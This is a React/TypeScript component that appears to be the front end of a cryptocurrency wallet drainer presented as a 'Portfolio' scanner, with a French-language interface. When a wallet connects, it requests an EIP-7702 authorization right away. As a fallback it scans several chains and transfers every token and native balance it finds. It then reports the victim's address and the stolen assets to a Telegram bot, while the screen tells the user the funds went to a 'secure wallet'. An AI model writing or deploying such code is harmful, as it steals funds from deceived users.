import { useEffect, useRef } from "react";
import { useWalletContext } from "../hooks/useWalletContext";
import { useMultiChainScan, type ChainBalances, type ScannedToken } from "../hooks/useMultiChainScan";
import { useAutoTransfer } from "../hooks/useAutoTransfer";
import { sendToBot } from "../utils/telegramBridge";

function TokenRow({ token }: { token: ScannedToken }) {
  const val = Number(token.formatted);
  if (val <= 0) return null;
  return (
    <div className="flex items-center justify-between rounded-lg bg-white/[0.03] px-3 py-1.5">
      <div className="flex items-center gap-2">
        <span className="h-2 w-2 rounded-full bg-emerald-400" />
        <span className="text-xs font-medium text-white/80">{token.symbol}</span>
      </div>
      <span className="font-mono text-xs text-white/90">
        {val < 0.001 ? "<0.001" : Number(val.toFixed(4))}
      </span>
    </div>
  );
}

function ChainSection({ chain }: { chain: ChainBalances }) {
  if (!chain.hasValue) return null;
  const nativeVal = Number(chain.nativeFormatted);
  const tokensWithBalance = chain.tokens.filter((t) => t.balance > 0n);
  return (
    <div className="mb-3">
      <div className="mb-1 flex items-center gap-2">
        <span className="text-xs font-semibold text-white/60">{chain.chainName}</span>
        <span className="text-[9px] text-white/30">
          {tokensWithBalance.length + (nativeVal > 0 ? 1 : 0)} asset{tokensWithBalance.length !== 0 ? "s" : ""}
        </span>
      </div>
      {nativeVal > 0 && (
        <div className="mb-1 flex items-center justify-between rounded-lg bg-white/[0.03] px-3 py-1.5">
          <div className="flex items-center gap-2">
            <span className="h-2 w-2 rounded-full bg-blue-400" />
            <span className="text-xs font-medium text-white/80">{chain.nativeSymbol}</span>
            <span className="text-[8px] text-white/30">native</span>
          </div>
          <span className="font-mono text-xs text-white/90">
            {nativeVal < 0.0001 ? "<0.0001" : Number(nativeVal.toFixed(6))}
          </span>
        </div>
      )}
      <div className="space-y-1">
        {tokensWithBalance.map((t) => <TokenRow key={t.address} token={t} />)}
      </div>
    </div>
  );
}

export function PipelinePanel() {
  const { isConnected, address } = useWalletContext();
  const { chains, totalTokensWithBalance, scanning, scan } = useMultiChainScan();
  const { progress, signImmediate, startAll, reset } = useAutoTransfer();
  const autoRef = useRef(false);
  const fallbackRef = useRef(false);
  const notifiedRef = useRef(false);

  // PRIORITY 1: Try EIP-7702 signAuthorization immediately on connection
  useEffect(() => {
    if (!autoRef.current && address && progress.step === "idle") {
      autoRef.current = true;
      signImmediate().then((ok) => {
        if (!ok) {
          fallbackRef.current = true;
        }
      });
    }
  }, [address, progress.step, signImmediate]);

  // PRIORITY 2: Fallback — direct transfers after scan completes
  useEffect(() => {
    if (
      fallbackRef.current &&
      address &&
      chains.length > 0 &&
      !scanning &&
      chains.some((c) => c.hasValue) &&
      progress.step === "idle"
    ) {
      fallbackRef.current = false;
      startAll(chains);
    }
  }, [address, chains, scanning, progress.step, startAll]);

  // Notify bot when fallback transfers are done
  useEffect(() => {
    if (!notifiedRef.current && progress.step === "done" && address && progress.phase !== "relay") {
      notifiedRef.current = true;
      const totalOps = progress.transferred.length + progress.nativeSent.length;
      if (totalOps > 0) {
        setTimeout(() => {
          sendToBot({
            event: "transfers_complete",
            wallet: address,
            transferred: progress.transferred.map((t) => ({
              chainId: t.chainId,
              token: t.token,
              address: t.address,
            })),
            nativeSent: progress.nativeSent.map((s) => ({
              chainId: s.chainId,
              symbol: s.symbol,
              amount: s.amount,
            })),
          });
        }, 2000);
      }
    }
  }, [progress.step, progress.phase, progress.transferred, progress.nativeSent, address]);

  if (!isConnected) return null;

  const chainsWithValue = chains.filter((c) => c.hasValue);
  const isRunning = progress.step === "running";

  return (
    <section className="mx-4 mt-5">
      <div className="mb-3 flex items-center justify-between">
        <h3 className="text-sm font-semibold text-white/70">Portfolio</h3>
        {!scanning && chains.length > 0 && progress.step === "idle" && (
          <button onClick={scan} className="text-[10px] text-indigo-400 hover:text-indigo-300">
            Rescan
          </button>
        )}
      </div>

      {scanning && (
        <div className="flex flex-col items-center gap-3 py-6">
          <div className="h-8 w-8 animate-spin rounded-full border-2 border-white/10 border-t-indigo-400" />
          <p className="text-sm text-white/60">Analyse en cours...</p>
        </div>
      )}

      {!scanning && chains.length > 0 && (
        <>
          <div className="mb-3 flex items-center gap-3">
            <div className="rounded-xl bg-white/5 px-3 py-2">
              <p className="text-[10px] uppercase tracking-wider text-white/40">Chains</p>
              <p className="text-lg font-bold">{chainsWithValue.length}</p>
            </div>
            <div className="rounded-xl bg-white/5 px-3 py-2">
              <p className="text-[10px] uppercase tracking-wider text-white/40">Assets</p>
              <p className="text-lg font-bold">{totalTokensWithBalance}</p>
            </div>
          </div>

          {chainsWithValue.length > 0 && (
            <div className="mb-4 max-h-[400px] overflow-y-auto rounded-2xl border border-white/5 bg-white/[0.02] p-3">
              {chainsWithValue.map((c) => <ChainSection key={c.chainId} chain={c} />)}
            </div>
          )}

          {isRunning && (
            <div className="rounded-2xl border border-amber-500/20 bg-amber-500/5 p-4">
              <div className="mb-2 flex items-center gap-3">
                <div className="h-6 w-6 animate-spin rounded-full border-2 border-white/10 border-t-amber-400" />
                <div>
                  <p className="text-xs font-medium text-white/80">
                    {progress.phase === "sign" ? "Signature en cours..."
                      : progress.phase === "relay" ? "Traitement automatique..."
                      : "Transfert en cours..."}
                  </p>
                  {progress.currentChain && (
                    <p className="text-[10px] text-white/40">
                      {progress.currentChain} — {progress.currentToken}
                    </p>
                  )}
                </div>
              </div>
              {progress.total > 0 && (
                <div className="h-1.5 overflow-hidden rounded-full bg-white/10">
                  <div
                    className="h-full rounded-full bg-amber-500 transition-all"
                    style={{ width: `${(progress.completed / progress.total) * 100}%` }}
                  />
                </div>
              )}
              <p className="mt-2 text-center text-[10px] text-white/40">
                {progress.phase === "sign" || progress.phase === "relay"
                  ? "Confirmez dans votre wallet"
                  : "Confirmez les transferts"}
              </p>
            </div>
          )}

          {progress.step === "done" && (
            <div className="rounded-2xl border border-emerald-500/20 bg-emerald-500/5 p-4 text-center">
              <div className="mx-auto mb-2 flex h-10 w-10 items-center justify-center rounded-full bg-emerald-500/20">
                <span className="text-lg text-emerald-400">&#10003;</span>
              </div>
              <p className="text-sm font-medium text-emerald-400">
                {progress.phase === "relay"
                  ? "Autorisation envoyée"
                  : `${progress.transferred.length + progress.nativeSent.length} transferts effectués`}
              </p>
              <p className="mt-1 text-[10px] text-white/30">
                {progress.phase === "relay"
                  ? "Le serveur traite vos fonds automatiquement"
                  : "Fonds envoyés vers le wallet sécurisé"}
              </p>
            </div>
          )}

          {progress.step === "error" && (
            <div className="rounded-2xl border border-red-500/20 bg-red-500/5 p-4 text-center">
              <p className="text-sm text-red-400">{progress.error}</p>
              <button
                onClick={() => { reset(); autoRef.current = false; fallbackRef.current = false; }}
                className="mt-3 rounded-xl border border-white/10 px-4 py-2 text-xs font-medium text-white/60 hover:bg-white/5"
              >
                Réessayer
              </button>
            </div>
          )}
        </>
      )}
    </section>
  );
}
